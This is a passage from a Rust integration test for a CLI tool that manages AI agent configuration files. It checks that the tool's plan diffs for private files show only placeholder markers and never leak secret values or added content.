    env.run(&["trust", "resign", "--yes"]).assert().success();

    // 1. Plan for initial addition: private agent file (.claude.json / settings)
    let (plan_out, plan_env) = all_json(&env, &["plan"]);
    assert!(plan_out.status.success());
    let raw = plan_env.raw;
    let files = raw["result"]["agents"][0]["files"].as_array().unwrap();
    let private_file = files
        .iter()
        .find(|f| f["private"] == true)
        .expect("has private file");
    let diff = private_file["diff"].as_str().unwrap();
    assert!(diff.contains("<private file added>"), "diff: {diff}");
    assert!(!diff.contains("DEMO_SECRET"), "diff: {diff}");
    assert_no_content_lines(diff);

    // Apply first
    let (sync_out, _) = all_json(&env, &["sync", "--yes"]);
    assert!(sync_out.status.success());

    // 2. Modify private file: add another environment variable
    let mut text2 = std::fs::read_to_string(env.config_dir().join("muster.toml")).unwrap();
    text2 = text2.replace("demo-server", "sensitive-addition");
    std::fs::write(env.config_dir().join("muster.toml"), text2).unwrap();
    env.run(&["trust", "resign", "--yes"]).assert().success();

    let (plan2_out, plan2_env) = all_json(&env, &["plan"]);
    assert!(plan2_out.status.success());
    let raw2 = plan2_env.raw;
    let files2 = raw2["result"]["agents"][0]["files"].as_array().unwrap();
    let private_file2 = files2
        .iter()
        .find(|f| f["private"] == true && f["changed"] == true)
        .expect("has modified private file");
    let diff2 = private_file2["diff"].as_str().unwrap();
    assert!(diff2.contains("<private file modified>"), "diff: {diff2}");
    assert!(!diff2.contains("sensitive-addition"), "diff: {diff2}");
    assert!(!diff2.contains("demo-server"), "diff: {diff2}");
    assert_no_content_lines(diff2);
}
